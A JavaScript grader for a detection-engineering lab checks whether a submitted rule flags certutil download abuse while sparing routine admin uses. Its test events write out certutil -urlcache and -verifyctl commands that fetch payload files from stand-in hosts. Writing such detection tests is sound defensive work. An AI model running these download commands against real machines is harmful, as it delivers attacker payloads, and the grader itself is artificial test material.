const fs = require("node:fs");
const path = require("node:path");

// A tiny detection engine: every condition in "all" must hold; matching is case-insensitive.
function matches(rule, event) {
  const conditions = rule?.detection?.all;
  if (!Array.isArray(conditions) || conditions.length === 0) return false;
  return conditions.every(c => {
    const value = String(event[c.field] ?? "").toLowerCase();
    if (c.contains !== undefined) return value.includes(String(c.contains).toLowerCase());
    if (c.containsAny !== undefined) return [].concat(c.containsAny).some(v => value.includes(String(v).toLowerCase()));
    if (c.endswith !== undefined) return value.endsWith(String(c.endswith).toLowerCase());
    if (c.equals !== undefined) return value === String(c.equals).toLowerCase();
    return false;
  });
}
const proc = (image, commandLine) => ({ EventID: 1, Image: image, CommandLine: commandLine, User: "LAB\\carl" });
const C = "C:\\Windows\\System32\\certutil.exe";

exports.runLabTests = function runLabTests({ workspacePath, manifest }) {
  let rule = null;
  try { rule = JSON.parse(fs.readFileSync(path.join(workspacePath, "rule.json"), "utf8")); } catch { rule = null; }
  const hit = event => { try { return matches(rule, event); } catch { return false; } };
  const valid = rule && typeof rule.id === "string" && typeof rule.title === "string" && ["low", "medium", "high", "critical"].includes(rule.level)
    && rule.logsource?.category === "process_creation";
  const cases = [
    { id: "classic", title: "Detect certutil -urlcache -split -f with an HTTP URL", kind: "malicious",
      ok: hit(proc(C, "certutil.exe -urlcache -split -f http://198.51.100.9/payload.exe C:\\Users\\Public\\p.exe")) },
    { id: "slash-and-case", title: "Detect the /urlcache form in mixed case", kind: "malicious",
      ok: hit(proc("C:\\WINDOWS\\system32\\CertUtil.exe", "CertUtil /URLCache /f https://files.lab-drop.test/a.dll a.dll")) },
    { id: "verifyctl", title: "Detect the -verifyctl download variant", kind: "malicious",
      ok: hit(proc(C, "certutil -verifyctl -split -f https://files.lab-drop.test/b.bin")) },
    { id: "hashfile", title: "Do not alert on certutil -hashfile, which admins run daily", kind: "legitimate",
      ok: valid && !hit(proc(C, "certutil -hashfile C:\\Installers\\setup.msi SHA256")) },
    { id: "store-listing", title: "Do not alert on certificate store listing", kind: "legitimate",
      ok: valid && !hit(proc(C, "certutil -store My")) },
    { id: "other-tool-mention", title: "Do not alert on a different program whose arguments mention certutil", kind: "legitimate",
      ok: valid && !hit(proc("C:\\Program Files\\Notepad++\\notepad++.exe", "notepad++ C:\\notes\\certutil-cheatsheet.txt http://wiki.lab.test")) },
  ].map(entry => ({ ...entry, severity: "high" }));
  const failed = cases.filter(entry => !entry.ok).length;
  return {
    contractVersion: 1,
    executedAt: new Date().toISOString(),
    challengeId: manifest.id,
    runnerId: "observability-12:v1",
    ok: failed === 0,
    cases,
    summary: { total: cases.length, failed },
  };
};

if (require.main === module) {
  Promise.resolve(exports.runLabTests({ workspacePath: process.argv[2], manifest: { id: "observability-12" } }))
    .then(result => process.stdout.write(result.ok ? "pass" : "fail"));
}
